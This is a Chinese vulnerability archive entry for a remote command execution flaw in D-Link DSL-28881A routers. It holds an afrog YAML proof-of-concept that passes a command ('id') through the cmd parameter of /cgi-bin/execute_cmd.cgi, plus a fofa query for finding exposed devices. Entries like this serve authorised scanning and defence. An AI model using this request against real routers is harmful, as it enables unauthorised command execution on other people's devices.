---
title: 'dlink-dsl-28881a-rce: D-Link DSL-28881A 远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: D-Link DSL-28881A
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dlink-dsl-28881a-rce.yaml
biupoc_url: https://poc.biu.life/ti/IBj5pZJWnlesb2i1aaB98D2y30h5hnSLqNocZwKVmbF-vUG-IODg_Lm2jlQYlB4NwoLPBfB4-qxGEe7sDh0J009U2viwHUFRQzwNQXM5
references:
- https://github.com/hktalent/MyDocs/blob/main/D-Link-DSL-28881A-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C-CVE-2020-24581.md
- https://www.anquanke.com/post/id/229323
- https://github.com/tzwlhack/Vulnerability/blob/main/D-link%20DSL-2888A%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20(CVE-2020-24581).md
- https://cn-sec.com/archives/1411079.html
- https://cn-sec.com/archives/2495385.html
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/D-Link-DSL-2888A-RCE-(CVE-2020-24581).json
- https://github.com/hktalent/MyDocs/blob/main/D-Link%20DSL-28881A%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%20CVE-2020-24577.md
- https://github.com/Threekiii/Awesome-POC
---

# dlink-dsl-28881a-rce: D-Link DSL-28881A 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IBj5pZJWnlesb2i1aaB98D2y30h5hnSLqNocZwKVmbF-vUG-IODg_Lm2jlQYlB4NwoLPBfB4-qxGEe7sDh0J009U2viwHUFRQzwNQXM5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：D-Link DSL-28881A
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

D-Link DSL，集无线、ADSL、路由、交换机、防火墙五大功能，DSL是一款带有路由功能的ADSL2/2+终端，它通过以太网接口与计算机相连，具有强大的路由功能。D-Link路由器系统存在远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限。fofa: body="DSL-2888A"

## PoC

```yaml
id: dlink-dsl-28881a-rce

info:
  name: D-Link DSL-28881A 远程命令执行
  author: daffainfo
  severity: critical
  description: |-
    D-Link DSL，集无线、ADSL、路由、交换机、防火墙五大功能，DSL是一款带有路由功能的ADSL2/2+终端，它通过以太网接口与计算机相连，具有强大的路由功能。D-Link路由器系统存在远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限。
    fofa: body="DSL-2888A"
  reference:
    - https://mp.weixin.qq.com/s/_BX38i-IqrpsvNx4_LyH5g
  tags: dlink,rce
  created: 2023/08/13

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/execute_cmd.cgi?timestamp=test&cmd=id
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_dlink-dsl-28881a-rce-d-link-dsl-28881a-远程命令执行.yaml`](../../pocs/2025/2025_dlink-dsl-28881a-rce-d-link-dsl-28881a-远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dlink-dsl-28881a-rce.yaml
- https://github.com/hktalent/MyDocs/blob/main/D-Link-DSL-28881A-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C-CVE-2020-24581.md
- https://www.anquanke.com/post/id/229323
- https://github.com/tzwlhack/Vulnerability/blob/main/D-link%20DSL-2888A%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20(CVE-2020-24581).md
- https://cn-sec.com/archives/1411079.html
- https://cn-sec.com/archives/2495385.html
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/D-Link-DSL-2888A-RCE-(CVE-2020-24581).json
- https://github.com/hktalent/MyDocs/blob/main/D-Link%20DSL-28881A%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%20CVE-2020-24577.md
- https://github.com/Threekiii/Awesome-POC
